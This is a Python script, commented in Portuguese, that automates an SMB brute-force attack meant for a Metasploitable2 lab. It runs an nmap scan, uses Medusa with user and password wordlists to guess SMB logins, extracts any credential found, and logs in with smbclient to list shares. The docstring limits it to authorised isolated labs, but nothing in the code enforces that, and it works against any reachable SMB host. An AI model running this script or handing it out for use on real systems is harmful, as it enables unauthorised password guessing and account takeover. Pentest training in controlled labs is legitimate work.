#!/usr/bin/env python3
"""
Script de apoio - Pentest controlado SMB (Kali -> Metasploitable2)
Uso: python3 run_attack.py <IP_DO_METASPLOITABLE>

ATENCAO: execute apenas contra maquinas de laboratorio que voce tem
autorizacao explicita para testar (ex.: Metasploitable2 em rede
isolada/host-only). Nunca aponte isto para alvos reais.
"""

import re
import subprocess
import sys
from datetime import datetime
from pathlib import Path

DIR = Path(__file__).resolve().parent
USERS_FILE = DIR / "users.txt"
PASSWORDS_FILE = DIR / "passwords.txt"

FOUND_RE = re.compile(r"User:\s*(\S+)\s+Password:\s*(\S+)")


def run(cmd, **kwargs):
    """Executa um comando mostrando a saida em tempo real e retorna o stdout completo."""
    print(f"\n$ {' '.join(cmd)}")
    result = subprocess.run(cmd, capture_output=True, text=True, **kwargs)
    print(result.stdout)
    if result.stderr:
        print(result.stderr, file=sys.stderr)
    return result.stdout


def scan_target(target):
    print(f"[1/4] Descobrindo host / confirmando SMB ativo em {target}")
    run(["nmap", "-p", "139,445", "-sV", target])


def run_medusa(target):
    print("\n[2/4] Iniciando ataque de forca bruta com Medusa (modulo smbnt)")
    output = run([
        "medusa",
        "-h", target,
        "-U", str(USERS_FILE),
        "-P", str(PASSWORDS_FILE),
        "-M", "smbnt",
        "-t", "4",
        "-f",
    ])

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    log_path = DIR / f"medusa_result_{timestamp}.log"
    log_path.write_text(output)
    print(f"Log salvo em: {log_path}")
    return output


def extract_credential(output):
    print("\n[3/4] Extraindo credencial encontrada do log")
    for line in output.splitlines():
        if "ACCOUNT FOUND" in line:
            print(line)
            match = FOUND_RE.search(line)
            if match:
                return match.group(1), match.group(2)
    print("Nenhuma credencial valida encontrada nesta rodada.")
    return None


def validate_with_smbclient(target, user, password):
    print(f"\n[4/4] Validando acesso via smbclient com {user}:{password}")
    run(["smbclient", "-L", f"//{target}", "-U", f"{user}%{password}"])

    print("\nPara entrar em um compartilhamento especifico, rode:")
    print(f"  smbclient //{target}/tmp -U {user}%{password}")


def main():
    if len(sys.argv) != 2:
        print(f"Uso: python3 {sys.argv[0]} <IP_METASPLOITABLE>")
        sys.exit(1)

    target = sys.argv[1]

    scan_target(target)
    medusa_output = run_medusa(target)
    credential = extract_credential(medusa_output)

    if credential is None:
        sys.exit(0)

    user, password = credential
    validate_with_smbclient(target, user, password)


if __name__ == "__main__":
    main()
